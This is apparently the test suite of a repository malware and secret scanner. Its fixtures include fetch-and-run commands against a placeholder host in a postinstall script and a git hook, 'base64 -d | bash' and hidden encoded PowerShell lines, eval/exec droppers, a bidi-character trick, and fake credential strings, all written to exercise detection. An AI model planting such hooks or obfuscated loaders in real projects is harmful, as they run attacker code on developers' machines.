"""Tests for Repo Malware Scanner. Standard library only:  python tests/run.py

Every test builds throwaway folders and git repositories inside its own temporary directory and
works only there. The "malware" and "secrets" in them are made-up text with the right shape;
nothing here is real or can run.
"""
import importlib.util
import json
import os
import random
import shutil
import string
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
_spec = importlib.util.spec_from_file_location("rms", os.path.join(ROOT, "repo-malware-scanner.py"))
rms = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(rms)

MB = 1024 * 1024
FAKE_CODE = "var z='-n1';(function(a,b){" + "".join("var q%d=a[b(0x%x)];" % (i, i) for i in range(1800)) + \
            "}(global,require));"
INFECTED = "module.exports = {};" + " " * 199 + FAKE_CODE + "\n"       # Pollilider's shape: gap, then dense code
FILLER = "// filler line to make the file a realistic size\n" * 4


def git(repo, *args):
    r = subprocess.run(["git", "-C", repo, "-c", "user.name=test", "-c", "user.email=test@example.invalid",
                        "-c", "core.autocrlf=false", "-c", "commit.gpgsign=false"] + list(args),
                       capture_output=True, text=True)
    if r.returncode != 0:
        raise AssertionError("git %s failed: %s" % (" ".join(args), r.stderr))
    return r.stdout.strip()


def make_old(root, days=60):
    old = time.time() - days * 86400
    for folder, dirs, files in os.walk(root):
        for name in files + dirs:
            try:
                os.utime(os.path.join(folder, name), (old, old))
            except OSError:
                pass
    os.utime(root, (old, old))


class Case(unittest.TestCase):
    def setUp(self):
        # realpath: the temporary folder is behind a link on macOS, and git reports the real path
        self._tmp = tempfile.TemporaryDirectory(prefix="rms-test-", ignore_cleanup_errors=True)
        self.addCleanup(self._tmp.cleanup)
        self.T = os.path.realpath(self._tmp.name)

    def path(self, rel):
        return os.path.join(self.T, *rel.split("/"))

    def write(self, rel, text="x", size=0):
        p = self.path(rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(os.urandom(size) if size else text.encode("utf-8"))
        return p

    def repo(self, rel, branch="main"):
        p = self.path(rel)
        os.makedirs(p, exist_ok=True)
        git(p, "init", "-q", "-b", branch, ".")
        return p

    def commit(self, repo, message="x"):
        git(repo, "add", "-A")
        git(repo, "commit", "-q", "-m", message)

    def with_origin(self, repo):
        """Give `repo` a remote called origin that holds what is committed so far."""
        origin = repo + "-origin.git"
        git(os.path.dirname(repo), "clone", "-q", "--bare", repo, origin)
        git(repo, "remote", "add", "origin", origin)
        git(repo, "fetch", "-q", "origin")
        git(repo, "branch", "-q", "--set-upstream-to=origin/main", "main")
        return origin

    def scan(self, root=None, **options):
        found = []
        scanner = rms.Scanner(found.append, lambda _t: None, **options)
        scanner.scan_roots([root or self.T], skip_system=False)
        return found, scanner

    def rel(self, finding_or_path):
        p = getattr(finding_or_path, "location", finding_or_path)
        return os.path.relpath(p, self.T).replace("\\", "/")

    def kinds(self, found, kind):
        return sorted(self.rel(f) for f in found if f.kind == kind)


class Pollilider(Case):
    def test_rule_matches_only_hidden_code(self):
        self.assertIsNotNone(rms.split_hidden(INFECTED.encode()))
        self.assertIsNone(rms.split_hidden(b"short line\n"))
        self.assertIsNone(rms.split_hidden(("name" + " " * 120 + "value " * 400 + "\n").encode()))   # a table
        long_json = json.dumps({"a": "x" * 3000}) + " " * 80 + json.dumps({"b": "y y " * 900})
        self.assertIsNone(rms.split_hidden(long_json.encode()))                                     # spaced text
        two_gaps = "a = 1;" + " " * 80 + "function b(){}" + "x" * 1200 + " " * 80 + "y" * 1200
        self.assertIsNone(rms.split_hidden(two_gaps.encode()))                                      # grammar files

    def test_found_in_repository_folder_and_archives(self):
        self.repo("proj")
        self.write("proj/commitlint.config.js", INFECTED)
        self.write("proj/clean.js", FILLER * 20)
        self.write("plain/init.js", INFECTED)
        self.write("plain/table.txt", ("name" + " " * 120 + "value\n") * 400)
        with zipfile.ZipFile(self.path("plain/pack.zip"), "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("proj/init.js", INFECTED)
        with tarfile.open(self.path("plain/pack.tar.gz"), "w:gz") as t:
            t.add(self.path("plain/init.js"), "proj/init.js")
        with zipfile.ZipFile(self.path("plain/fine.zip"), "w") as z:
            z.writestr("a.js", FILLER * 40)
        found, _ = self.scan(check_secrets=False)
        self.assertEqual(self.kinds(found, rms.KIND_INFECTED), ["plain/init.js", "proj/commitlint.config.js"])
        self.assertEqual(self.kinds(found, rms.KIND_ARCHIVE), ["plain/pack.tar.gz", "plain/pack.zip"])
        self.assertTrue(all(f.detail.startswith("Pollilider") for f in found if f.kind == rms.KIND_INFECTED))

    def test_cleaning_removes_only_the_hidden_code_and_backups_are_not_rescanned(self):
        self.repo("proj")
        target = self.write("proj/commitlint.config.js", "'use strict';\n" + INFECTED + "// end\n")
        self.write("proj/.gitignore", "node_modules\nconfig.bat\n")
        self.write("proj/config.bat", "echo")
        archive = self.path("proj/pack.zip")
        with zipfile.ZipFile(archive, "w") as z:
            z.writestr("init.js", INFECTED)
        found, _ = self.scan(check_secrets=False)
        cleaner = rms.Cleaner()
        cleaner.backup_root = self.path("proj/" + rms.BACKUP_PREFIX + "test")     # inside the scanned repository
        for f in found:
            if f.fixable:
                f.status = cleaner.fix(f)
        with open(target) as fh:
            self.assertEqual(fh.read(), "'use strict';\nmodule.exports = {};\n// end\n")
        with open(self.path("proj/.gitignore")) as fh:
            self.assertEqual(fh.read(), "node_modules\n")
        self.assertFalse(os.path.exists(self.path("proj/config.bat")))
        self.assertFalse(os.path.exists(archive))
        self.assertTrue(os.path.isdir(cleaner.backup_root))
        again, _ = self.scan(check_secrets=False)
        self.assertEqual([(f.kind, self.rel(f)) for f in again], [])

    def test_infected_branch_is_found_and_repaired(self):
        repo = self.repo("proj")
        self.write("proj/cfg.js", "module.exports = {};\n")
        self.write("proj/a.txt", "one\n")
        self.commit(repo)
        self.with_origin(repo)
        self.write("proj/cfg.js", INFECTED)
        git(repo, "commit", "-q", "-a", "--amend", "-m", "x")        # the tip is rewritten, as the worm does
        bad = git(repo, "rev-parse", "main")
        found, _ = self.scan(check_secrets=False)
        branch = [f for f in found if f.kind == rms.KIND_BRANCH]
        self.assertEqual(len(branch), 1)
        self.assertEqual(branch[0].action, "branch")
        # uncommitted work blocks the repair and nothing is changed
        self.write("proj/a.txt", "edited\n")
        with self.assertRaises(RuntimeError):
            rms.Cleaner().fix(branch[0])
        self.assertEqual(git(repo, "rev-parse", "main"), bad)
        self.write("proj/a.txt", "one\n")
        self.assertIn("reset", rms.Cleaner().fix(branch[0]))
        self.assertEqual(git(repo, "rev-parse", "main"), git(repo, "rev-parse", "origin/main"))
        self.assertIn(bad, git(repo, "for-each-ref", "--format=%(objectname)", "refs/malware-backup"))
        with open(self.path("proj/cfg.js")) as fh:
            self.assertEqual(fh.read().strip(), "module.exports = {};")
        again, _ = self.scan(check_secrets=False)
        self.assertEqual(self.kinds(again, rms.KIND_BRANCH), [])

    def test_branch_without_a_clean_remote_copy_is_information_only(self):
        repo = self.repo("proj")
        self.write("proj/cfg.js", INFECTED)
        self.commit(repo)
        found, _ = self.scan(check_secrets=False)
        branch = [f for f in found if f.kind == rms.KIND_BRANCH]
        self.assertEqual(len(branch), 1)
        self.assertIsNone(branch[0].action)

    def test_report_states_whether_the_scan_finished(self):
        found, scanner = self.scan()
        self.assertIn("Scan state: finished", rms.report_text("x", scanner, found))
        self.assertIn("STOPPED EARLY", rms.report_text("x", scanner, found, "stopped"))


class SuspiciousCode(Case):
    def test_flagged_and_not_flagged(self):
        self.repo("proj")

        def w(rel, text):
            self.write("proj/" + rel, text)
        w("src/bidi.js", FILLER + "if (role !== 'admin\u202e \u2066// check\u2069 \u2066') { deny(); }\n")
        w("src/evalatob.js", FILLER + "const x = eval(atob('Y29uc29sZS5sb2coMSk='));\n")
        w("src/buf.js", FILLER + "new Function(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())();\n")
        w("src/drop.py", "import base64\n" * 6 + "exec(base64.b64decode('cHJpbnQoMSk='))\n")
        w("src/run.sh", "#!/bin/sh\n" + "# filler\n" * 15 + "echo ZWNobyBoaQ== | base64 -d | bash\n")
        w("src/enc.ps1", "# filler\n" * 15 + "powershell -NoP -W Hidden -enc " + "QQBCAEMA" * 20 + "\n")
        w("package.json", json.dumps({"name": "x", "scripts": {
            "postinstall": "curl -s http://example.invalid/a.sh | sh", "build": "tsc"}}, indent=2) + " " * 40)
        self.write("proj/.git/hooks/pre-commit", "#!/bin/sh\ncurl -s http://example.invalid/x | sh\n")
        # ordinary code that looks similar
        w("ok/normal.js", FILLER + "const data = JSON.parse(atob(token.split('.')[1]));\n"
                                   "const b = Buffer.from(s, 'base64');\nmodule.exports = eval;\n")
        w("ok/normal.py", "import base64, zlib\n" * 5 + "data = zlib.decompress(base64.b64decode(blob))\n")
        w("ok/install.sh", "#!/bin/sh\n" + "# filler\n" * 15 + "curl -fsSL https://example.org/i.sh | sh\n")
        w("ok/doc.md", "# Notes\n" * 20 + "Attackers write `eval(atob('...'))` and `base64 -d | bash`.\n")
        w("ok/sub/package.json", json.dumps({"name": "y", "scripts": {
            "postinstall": "patch-package && husky install"}}, indent=2) + " " * 60)
        self.write("proj/.git/hooks/pre-push", '#!/bin/sh\n. "$(dirname "$0")/_/husky.sh"\nnpx lint-staged\n')
        self.write("plain/evalatob.js", FILLER * 30 + "eval(atob('Y29uc29sZS5sb2coMSk='));\n")   # not in a repository
        found, _ = self.scan(check_secrets=False)
        self.assertEqual(self.kinds(found, rms.KIND_SUSPICIOUS), sorted(
            "proj/" + n for n in ("src/bidi.js", "src/evalatob.js", "src/buf.js", "src/drop.py", "src/run.sh",
                                  "src/enc.ps1", "package.json", ".git/hooks/pre-commit")))


class Packages(Case):
    def test_lock_files_are_read(self):
        lock = self.write("app/package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "": {"name": "app"}, "node_modules/lodash": {"version": "4.17.21"},
            "node_modules/@types/node": {"version": "20.11.0"}, "node_modules/linked": {"link": True}}}))
        yarn = self.write("app/yarn.lock", '# yarn lockfile v1\n\n\nlodash@^4.17.0:\n  version "4.17.21"\n  resolved '
                                           '"https://example.invalid/x.tgz"\n\n"@types/node@^20":\n  version "20.11.0"\n')
        req = self.write("py/requirements.txt", "requests==2.31.0\nflask>=2.0\nDjango[argon2]==4.2.7  # pinned\n")
        npm = {("npm", "lodash", "4.17.21"), ("npm", "@types/node", "20.11.0")}
        self.assertEqual(rms.packages_in_lockfile(lock), npm)
        self.assertEqual(rms.packages_in_lockfile(yarn), npm)
        self.assertEqual(rms.packages_in_lockfile(req), {("PyPI", "requests", "2.31.0"), ("PyPI", "Django", "4.2.7")})

    def test_only_malware_records_are_reported_and_nothing_is_sent_unless_asked(self):
        self.repo("app")
        self.write("app/package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "node_modules/good": {"version": "1.0.0"}, "node_modules/evil": {"version": "6.6.6"}}}))
        sent = []

        def fake_post(url, body, timeout=60):                  # stands in for the online database
            sent.append(body)
            return {"results": [{"vulns": [{"id": "MAL-2000-1"}, {"id": "GHSA-xxxx"}]}
                                if q["package"]["name"] == "evil" else {"vulns": [{"id": "GHSA-yyyy"}]}
                                for q in body["queries"]]}
        original, rms.http_post_json = rms.http_post_json, fake_post
        self.addCleanup(setattr, rms, "http_post_json", original)
        found, _ = self.scan()
        self.assertEqual(sent, [])
        self.assertEqual(self.kinds(found, rms.KIND_PACKAGE), [])
        found, scanner = self.scan(check_packages=True)
        self.assertEqual(len(sent), 1)
        self.assertEqual(set(sent[0]), {"queries"})
        self.assertEqual({tuple(sorted(q)) for q in sent[0]["queries"]}, {("package", "version")})
        hits = [f for f in found if f.kind == rms.KIND_PACKAGE]
        self.assertEqual(len(hits), 1)
        self.assertIn("evil", hits[0].detail)
        self.assertIn("MAL-2000-1", hits[0].detail)
        self.assertNotIn("GHSA", hits[0].detail)
        self.assertEqual(scanner.packages, 2)


class Secrets(Case):
    def setUp(self):
        super().setUp()
        rnd = random.Random(7)

        def pick(n, chars=string.ascii_letters + string.digits):
            return "".join(rnd.choice(chars) for _ in range(n))
        self.pick = pick
        # random text in the shape of each kind of key; none of these was ever issued by a service
        self.fake = {"aws": "AKIA" + pick(16, string.ascii_uppercase + string.digits), "gh": "ghp_" + pick(36),
                     "google": "AIza" + pick(35), "stripe": "sk_live_" + pick(24),
                     "slack": "xoxb-" + pick(12, string.digits) + "-" + pick(24), "dbpw": "Kx9" + pick(10),
                     "pw": "Tr0ub4dor" + pick(4)}

    def test_committed_secrets_are_found_masked_and_marked_when_pushed(self):
        repo, fake = self.repo("app"), self.fake

        def w(rel, text):
            self.write("app/" + rel, text)
        w("config/settings.py", "DEBUG = False\nAWS_KEY = '%s'\nDATABASE_URL = 'postgres://app:%s@db.internal."
                                "example.org:5432/app'\n" % (fake["aws"], fake["dbpw"]))
        w("src/api.js", "const c = new Client({ token: '%s' });\nconst key = \"%s\";\n" % (fake["gh"], fake["google"]))
        w(".env.production", "NODE_ENV=production\nSTRIPE_KEY=%s\nDB_PASSWORD=%s\n" % (fake["stripe"], fake["pw"]))
        w("deploy/id_rsa.pem", "-----BEGIN RSA PRIVATE KEY-----\n" + self.pick(64) + "\n-----END RSA PRIVATE KEY-----\n")
        # look-alikes
        w(".gitignore", ".env\n")
        w("src/ok.js", "const password = process.env.DB_PASSWORD;\nconst cfg = { password: 'required', token: "
                       "'refreshToken', apiKey: 'YOUR_API_KEY_HERE1' };\nconst url = 'postgres://user:password@"
                       "localhost:5432/dev';\nconst k = 'AKIAIOSFODNN7EXAMPLE';\n")
        w("src/form.py", "password = request.form['password']\napi_key = os.environ['API_KEY']\n"
                         "secret = settings.SECRET_KEY\ntoken = generate_token(32)\n")
        w("tests/test_login.py", "password = 'Sup3rS3cretTest99'\n")
        w("docs/setup.md", "Set `password: 'Hunter2Hunter2x9'` in the config.\n")
        w(".env.example", "DB_PASSWORD=Abc12345Xyz987\n")
        w("package-lock.json", '{"x": {"integrity": "sha512-%s", "token": "%s"}}\n' % (self.pick(80), fake["gh"]))
        self.commit(repo)
        self.with_origin(repo)
        w("src/late.js", "const slack = '%s';\n" % fake["slack"])           # committed after the push
        self.commit(repo, "late")
        w(".env", "GITHUB_TOKEN=ghp_%s\n" % self.pick(36))                   # ignored: where secrets belong
        w("untracked.js", "const t = 'ghp_%s';\n" % self.pick(36))          # never committed
        found, _ = self.scan()
        secrets = {self.rel(f): f for f in found if f.kind == rms.KIND_SECRET}
        self.assertEqual(sorted(secrets), sorted("app/" + n for n in (
            "config/settings.py", "src/api.js", ".env.production", "deploy/id_rsa.pem", "src/late.js")))
        for value in fake.values():
            for f in found:
                self.assertNotIn(value, f.detail)
        self.assertIn("Pushed", secrets["app/config/settings.py"].detail)
        self.assertIn("origin/main", secrets["app/config/settings.py"].detail)
        self.assertIn("not found on the remote", secrets["app/src/late.js"].detail)
        off, _ = self.scan(check_secrets=False)
        self.assertEqual(self.kinds(off, rms.KIND_SECRET), [])
        self.assertEqual(rms.mask_secret(b"abcdef"), "a\u2026 (6 characters)")


class DeleteFiles(Case):
    def test_delete_moves_the_whole_file_to_the_backup_folder(self):
        repo = self.repo("app")
        bad = self.write("app/x.js", INFECTED)
        self.write("app/keep.js", FILLER)
        self.commit(repo)
        found, _ = self.scan()
        cleaner = rms.Cleaner()
        cleaner.backup_root = self.path("backup")
        infected = [f for f in found if f.kind == rms.KIND_INFECTED][0]
        self.assertEqual(cleaner.delete_file(infected), rms.DELETED_STATUS)
        self.assertFalse(os.path.exists(bad))
        self.assertTrue(os.path.exists(self.path("app/keep.js")))
        copies = [os.path.join(d, n) for d, _, names in os.walk(cleaner.backup_root) for n in names]
        self.assertEqual([os.path.basename(c) for c in copies], ["x.js.infected-backup"])
        with open(copies[0], encoding="utf-8") as fh:
            self.assertEqual(fh.read(), INFECTED)
        self.assertEqual(cleaner.delete_file(infected), "Already gone")
        # rows that are not one file are refused: a branch row points at the whole repository
        branch = [f for f in found if f.kind == rms.KIND_BRANCH][0]
        with self.assertRaises(RuntimeError):
            cleaner.delete_file(branch)
        folder = rms.Finding(rms.KIND_REVIEW, repo, "x")
        with self.assertRaises(RuntimeError):
            cleaner.delete_file(folder)
        self.assertTrue(os.path.isdir(os.path.join(repo, ".git")))


class IgnoreList(Case):
    def setUp(self):
        super().setUp()
        store = self.path("app-data")                 # never the real per-user folder
        os.makedirs(store)
        real = rms.data_dir
        rms.data_dir = lambda: store
        self.addCleanup(setattr, rms, "data_dir", real)

    def test_ignored_rows_stay_hidden_until_the_problem_changes(self):
        repo = self.repo("work/app")
        rnd = random.Random(3)
        demo = "Hw4Lq9zT" + "".join(rnd.choice(string.ascii_letters + string.digits) for _ in range(8))
        self.write("work/app/seed.py", "ADMIN_PASSWORD = '%s'\n" % demo)
        self.write("work/app/other.py", "DB_PASSWORD = 'Zq7%sx'\n" % demo[::-1])
        self.write("work/app/x.js", INFECTED)
        self.commit(repo)
        found, _ = self.scan(self.path("work"))
        seed = [f for f in found if self.rel(f) == "work/app/seed.py"]
        self.assertEqual(len(seed), 1)
        infected = [f for f in found if f.kind == rms.KIND_INFECTED]
        self.assertEqual(len(infected), 1)

        # confirmed malware cannot be hidden; the judgement call can
        self.assertEqual(rms.ignore_findings(infected), [])
        self.assertEqual(rms.ignore_findings(seed), seed)
        shown, hidden = rms.split_ignored(found)
        self.assertEqual([self.rel(f) for f in hidden], ["work/app/seed.py"])
        self.assertIn("work/app/other.py", [self.rel(f) for f in shown])
        self.assertIn(infected[0], shown)
        with open(rms.ignored_path(), encoding="utf-8") as fh:
            self.assertNotIn(demo, fh.read())          # the list stores the masked text only

        # lines move: still the same finding
        self.write("work/app/seed.py", "# seed data\n\n\nADMIN_PASSWORD = '%s'\n" % demo)
        self.commit(repo, "move")
        again, _ = self.scan(self.path("work"))
        self.assertEqual([self.rel(f) for f in rms.split_ignored(again)[1]], ["work/app/seed.py"])

        # the report-only mode leaves it out too, and says so
        out = self.path("report.txt")
        rms.run_headless(["x", "--scan", self.path("work"), "--report", out])
        with open(out, encoding="utf-8") as fh:
            text = fh.read()
        self.assertNotIn("seed.py", text)
        self.assertIn("other.py", text)
        self.assertIn("Not listed: 1 finding", text)
        rms.run_headless(["x", "--scan", self.path("work"), "--report", out, "--show-ignored"])
        with open(out, encoding="utf-8") as fh:
            self.assertIn("seed.py", fh.read())

        # another secret appears in the ignored file: shown again
        self.write("work/app/seed.py", "ADMIN_PASSWORD = '%s'\nAPI_SECRET = 'Rk4%s'\n" % (demo, demo[3:]))
        self.commit(repo, "more")
        later, _ = self.scan(self.path("work"))
        self.assertIn("work/app/seed.py", [self.rel(f) for f in rms.split_ignored(later)[0]])

        # and taking it off the list brings it back
        rms.unignore(list(rms.load_ignored()))
        self.assertEqual(rms.split_ignored(again)[1], [])


class DiskCleanup(Case):
    def scan_cleanup(self, days=30):
        items = []
        scanner = rms.CleanupScanner(items.append, lambda _t: None, days=days)
        scanner.scan([self.T], skip_system=False)
        return items, scanner

    def listed(self, items, category):
        return sorted(self.rel(p) for i in items if i.category == category for p in i.paths)

    def test_leftovers_only_in_projects_not_touched_lately(self):
        repo = self.repo("old-node")
        self.write("old-node/package.json", "{}")
        self.write("old-node/src/a.js")
        self.write("old-node/.gitignore", "node_modules\ndist\n")
        self.write("old-node/node_modules/pkg/big.bin", size=2 * MB)
        self.write("old-node/dist/out.bin", size=2 * MB)
        self.write("old-node/build/keep.bin", size=2 * MB)          # tracked by git: part of the project
        self.commit(repo)
        make_old(repo)
        self.write("fresh-node/package.json", "{}")
        self.write("fresh-node/node_modules/pkg/big.bin", size=2 * MB)
        self.write("rust/Cargo.toml")
        self.write("rust/src/main.rs")
        self.write("rust/target/debug/big.bin", size=3 * MB)
        self.write("py/pyproject.toml")
        self.write("py/app/x.py")
        self.write("py/venv/pyvenv.cfg")
        self.write("py/venv/lib/big.bin", size=2 * MB)
        self.write("py/app/__pycache__/a.pyc", size=MB)
        self.write("py/app/sub/__pycache__/b.pyc", size=MB)
        # folders with a leftover's name that are not leftovers
        self.write("notproj/build/data.bin", size=2 * MB)
        self.write("tool/node_modules/big.bin", size=2 * MB)
        self.write("nogit/package.json", "{}")
        self.write("nogit/dist/big.bin", size=2 * MB)
        self.write("data/env/readings.bin", size=2 * MB)
        for name in ("rust", "py", "notproj", "tool", "nogit", "data"):
            make_old(self.path(name))
        items, _ = self.scan_cleanup()
        self.assertEqual(self.listed(items, rms.C_ARTIFACT), sorted([
            "old-node/node_modules", "old-node/dist", "rust/target", "py/venv", "py/app/__pycache__",
            "py/app/sub/__pycache__"]))
        by = {self.rel(i.location): i for i in items}
        self.assertGreaterEqual(by["rust/target"].size, 3 * MB)
        freed = rms.delete_cleanup_item(by["old-node/node_modules"])
        self.assertGreaterEqual(freed, 2 * MB)
        self.assertFalse(os.path.exists(self.path("old-node/node_modules")))
        self.assertTrue(os.path.exists(self.path("old-node/src/a.js")))

    def test_projects_in_use_keep_their_leftovers(self):
        self.write("rust/Cargo.toml")
        self.write("rust/target/debug/big.bin", size=2 * MB)
        make_old(self.path("rust"), days=60)
        items, _ = self.scan_cleanup(days=365)                     # 60 days old is still "in use" at this limit
        self.assertEqual(self.listed(items, rms.C_ARTIFACT), [])

    def test_a_folder_that_is_not_a_leftover_is_refused(self):
        self.write("work/src/keep.txt", size=MB)
        item = rms.CleanupItem(rms.C_ARTIFACT, [self.path("work/src")], "not a leftover")
        with self.assertRaises(RuntimeError):
            rms.delete_cleanup_item(item)
        self.assertTrue(os.path.exists(self.path("work/src/keep.txt")))

    def test_duplicate_clones_and_what_blocks_removing_them(self):
        seed = self.repo("seed")
        self.write("seed/readme.txt")
        self.write("seed/.gitignore", ".env\nnode_modules\n")
        self.commit(seed)
        origin = self.path("origin.git")
        git(self.T, "clone", "-q", "--bare", seed, origin)
        git(seed, "remote", "add", "origin", origin)              # the seed is itself one of the clones
        names = ("seed", "Downloads/app", "Projects/app", "Projects/app-old", "Projects/app-stash")
        for name in names[1:]:
            os.makedirs(os.path.dirname(self.path(name)), exist_ok=True)
            git(self.T, "clone", "-q", origin, self.path(name))
        git(seed, "fetch", "-q", "origin")
        self.write("Downloads/app/new.txt")                                   # uncommitted
        self.write("Projects/app/.env", "SECRET=1")                           # ignored, exists only here
        self.write("Projects/app-old/local.txt")
        self.commit(self.path("Projects/app-old"), "local only")              # never pushed
        self.write("Projects/app-stash/readme.txt", "changed")
        git(self.path("Projects/app-stash"), "stash", "-q")
        self.write("seed/node_modules/x/y.js")                                # ignored leftovers do not count
        items, scanner = self.scan_cleanup()
        clones = {self.rel(i.location): i for i in items if i.category == rms.C_REPO}
        self.assertEqual(sorted(clones), sorted(names))
        self.assertEqual(sorted(k for k, i in clones.items() if i.deletable), ["seed"])
        self.assertIn("uncommitted", clones["Downloads/app"].note)
        self.assertIn(".env", clones["Projects/app"].note)
        self.assertIn("never pushed", clones["Projects/app-old"].note)
        self.assertIn("stash", clones["Projects/app-stash"].note)
        self.assertEqual(len({i.group for i in clones.values()}), 1)
        for name in names[1:]:
            with self.assertRaises(RuntimeError):
                rms.delete_cleanup_item(clones[name], scanner)
            self.assertTrue(os.path.isdir(self.path(name)))
        # work added after the scan also blocks it
        self.write("seed/just-added.txt")
        with self.assertRaises(RuntimeError):
            rms.delete_cleanup_item(clones["seed"], scanner)
        self.assertTrue(os.path.isdir(self.path("seed")))
        os.remove(self.path("seed/just-added.txt"))
        rms.delete_cleanup_item(clones["seed"], scanner)
        self.assertFalse(os.path.exists(self.path("seed")))

    def test_duplicate_and_old_archives(self):
        repo = self.repo("code/app")
        self.write("code/app/a.txt")
        self.commit(repo)
        blob = os.urandom(MB + 5000)
        for name in ("Downloads/backup.zip", "Desktop/backup (1).zip"):
            with open(self.write(name), "wb") as fh:
                fh.write(blob)
        self.write("Desktop/other.zip", size=MB + 5000)                       # same size, different content
        old = self.write("Downloads/app-main.zip", size=MB + 100)
        os.utime(old, (time.time() - 90 * 86400,) * 2)
        self.write("Downloads/app-v2.zip", size=MB + 200)                     # recent
        self.write("Downloads/small.zip", size=2000)
        items, scanner = self.scan_cleanup()
        self.assertEqual(self.listed(items, rms.C_ARCHIVE), ["Desktop/backup (1).zip", "Downloads/backup.zip"])
        self.assertEqual(self.listed(items, rms.C_REPO_ARCHIVE), ["Downloads/app-main.zip"])
        self.assertIn("Can be reclaimed", rms.cleanup_report("x", scanner, items))

    def test_sizes_are_readable(self):
        self.assertEqual(rms.format_size(5 * 1024 ** 3 + 54 * MB), "5.05 GB")
        self.assertEqual(rms.format_size(3 * MB), "3 MB")
        self.assertEqual(rms.format_size(12), "12 bytes")


class Updates(Case):
    def release(self, tag, names):
        base = "https://github.com/%s/releases/download/%s/" % (rms.GITHUB_REPO, tag)
        return json.dumps({"tag_name": tag, "body": "notes", "html_url": "https://example.invalid/r",
                           "assets": [{"name": n, "browser_download_url": base + n} for n in names]}).encode()

    def check(self, tag, names, version="1.0.5"):
        original = (rms.http_get, rms.APP_VERSION)
        self.addCleanup(lambda: (setattr(rms, "http_get", original[0]), setattr(rms, "APP_VERSION", original[1])))
        rms.APP_VERSION = version
        rms.http_get = lambda url, **_k: self.release(tag, names)          # stands in for GitHub
        return rms.check_for_update()

    def test_versions_compare_as_numbers(self):
        self.assertGreater(rms.parse_version("v1.0.10"), rms.parse_version("1.0.9"))
        self.assertEqual(rms.parse_version("v1.0.3"), rms.parse_version("1.0.3"))

    def test_update_offered_only_when_newer_and_complete(self):
        everything = [rms.platform_asset(), "SHA256SUMS.txt"]
        info = self.check("v1.0.6", everything)
        self.assertEqual(info["version"], "1.0.6")
        self.assertTrue(info["asset_url"].endswith(rms.platform_asset()))
        self.assertIsNone(self.check("v1.0.5", everything))
        self.assertIsNone(self.check("v1.0.4", everything))
        self.assertIsNone(self.check("v1.0.6", ["SHA256SUMS.txt"]))            # no program for this system


class Paths(Case):
    def test_backups_stay_in_the_backup_folder(self):
        cleaner = rms.Cleaner()
        cleaner.backup_root = self.path("backups")
        dest = cleaner._backup_dest(self.write("some/dir/file.js"))
        self.assertTrue(os.path.normcase(dest).startswith(os.path.normcase(cleaner.backup_root)))
        self.assertTrue(dest.endswith(".infected-backup"))

    @unittest.skipUnless(os.name == "nt", "WSL paths exist only on Windows")
    def test_wsl_paths_are_recognised(self):
        self.assertEqual(rms.wsl_split("\\\\wsl.localhost\\Ubuntu\\home\\me\\app"), ("Ubuntu", "/home/me/app"))
        self.assertIsNone(rms.wsl_split("C:\\Users\\me\\app"))
        self.assertEqual(rms.git_cmd("\\\\wsl$\\Ubuntu\\home\\me\\app")[:4], ["wsl.exe", "-d", "Ubuntu", "-e"])
        cleaner = rms.Cleaner()
        cleaner.backup_root = self.path("backups")
        dest = cleaner._backup_dest("\\\\wsl.localhost\\Ubuntu\\home\\me\\init")
        self.assertTrue(os.path.normcase(dest).startswith(os.path.normcase(cleaner.backup_root)))


if __name__ == "__main__":
    unittest.main()
